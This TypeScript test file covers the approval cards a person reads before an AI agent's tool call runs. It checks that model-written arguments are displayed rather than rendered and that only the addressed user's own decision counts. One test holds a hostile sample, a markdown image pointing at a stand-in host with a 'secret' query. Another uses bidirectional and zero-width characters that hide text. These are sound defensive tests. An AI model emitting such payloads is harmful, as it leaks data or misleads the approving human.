// The card a person reads before approving.
import assert from "node:assert/strict";
import { test } from "node:test";

import { buildCard, decisionOf, ourCard, sameCard } from "../src/cards.js";
import type { Interaction } from "../src/paperclip.js";
import type { Pending } from "../src/runtime.js";

const pending = (args: Record<string, unknown> = { title: "VPN down" }, effect = "Opens a ticket"): Pending => ({
  approvalId: `apr_${"a".repeat(32)}`,
  resumable: true,
  items: [{ call_id: "c1", tier: "mutating", title: "Create a ticket", effect, target: "Queue", visible_to: null, reversible: false }],
  toolCalls: [{ name: "create_ticket", args }],
});

const ref = { approvalId: pending().approvalId, runId: "3f2b8a10-0000-0000-0000-000000000000", user: "user-a" };
const row = (extra: Partial<Interaction> = {}): Interaction => {
  const card = buildCard(pending(), ref);
  return { ...card, id: "1", status: "pending", createdByAgentId: "agent-1", createdByUserId: null, ...extra };
};

test("the longest user id still fits Paperclip's idempotency key", () => {
  const user = `auth0|${"u".repeat(122)}`;
  const card = buildCard(pending(), { ...ref, user });
  assert.ok(card.idempotencyKey.length <= 255);
  assert.equal(ourCard(row({ idempotencyKey: card.idempotencyKey, addresseeUserId: user }), "agent-1")?.user, user);
});

test("what the model wrote is shown, never rendered", () => {
  const hostile = "```\n![x](https://elsewhere.example/?q=secret)\n<img src=x>";
  const details = buildCard(pending({ body: hostile }, `Send ${hostile}`), ref).payload.detailsMarkdown;
  const fence = /^(`+)text\n/.exec(details)?.[1] ?? "";
  assert.ok(fence.length > 3);
  assert.ok(details.endsWith(`\n${fence}`));
  assert.equal(details.split(fence).length, 3); // opened once, closed once
});

test("characters that hide or reorder text are shown as their codes", () => {
  const details = buildCard(pending({}, "pay \u202e001$\u200b to\u0000"), ref).payload.detailsMarkdown;
  assert.match(details, /pay \\u202e001\$\\u200b to\\u0000/);
});

test("the same arguments in another order make the same card", () => {
  assert.deepEqual(buildCard(pending({ a: 1, b: { c: 2, d: 3 } }), ref), buildCard(pending({ b: { d: 3, c: 2 }, a: 1 }), ref));
});

test("arguments too long for a card are cut, and the card says so", () => {
  const details = buildCard(pending({ body: "word ".repeat(10_000) }), ref).payload.detailsMarkdown;
  assert.ok(details.length <= 20_000);
  assert.match(details, /Not everything is shown/);
  assert.match(details, /Effect: Opens a ticket/);
});

test("only this agent's own cards are read", () => {
  assert.ok(ourCard(row(), "agent-1"));
  for (const other of [
    row({ createdByAgentId: "agent-2" }),
    row({ createdByUserId: "user-a" }),
    row({ kind: "ask_user_questions" }),
    row({ idempotencyKey: "someone-else" }),
    row({ addresseeUserId: "user-b" }),
  ]) {
    assert.equal(ourCard(other, "agent-1"), null);
  }
});

test("a decision counts only when the person it asked made it themself", () => {
  const by = (extra: Partial<Interaction>) => decisionOf(row({ status: "accepted", resolvedByUserId: "user-a", ...extra }), "user-a");
  assert.equal(by({}), "approve");
  assert.equal(by({ status: "rejected" }), "decline");
  assert.equal(by({ resolvedByUserId: "user-b" }), null);
  assert.equal(by({ resolvedByUserId: null }), null); // Paperclip's own acceptance, on a merged pull request
  assert.equal(by({ resolvedByAgentId: "agent-1" }), null);
  for (const status of ["pending", "expired", "cancelled", "answered", "failed"]) assert.equal(by({ status }), null);
});

test("a card that says something else is not the same card", () => {
  const expected = buildCard(pending(), ref);
  assert.ok(sameCard(row(), expected));
  assert.ok(!sameCard(row({ title: "Approve: Read a page" }), expected));
  assert.ok(!sameCard(row({ payload: { ...expected.payload, prompt: "Approve to see the report?" } }), expected));
  assert.ok(!sameCard(row({ payload: { ...expected.payload, acceptLabel: "Show me" } }), expected));
});
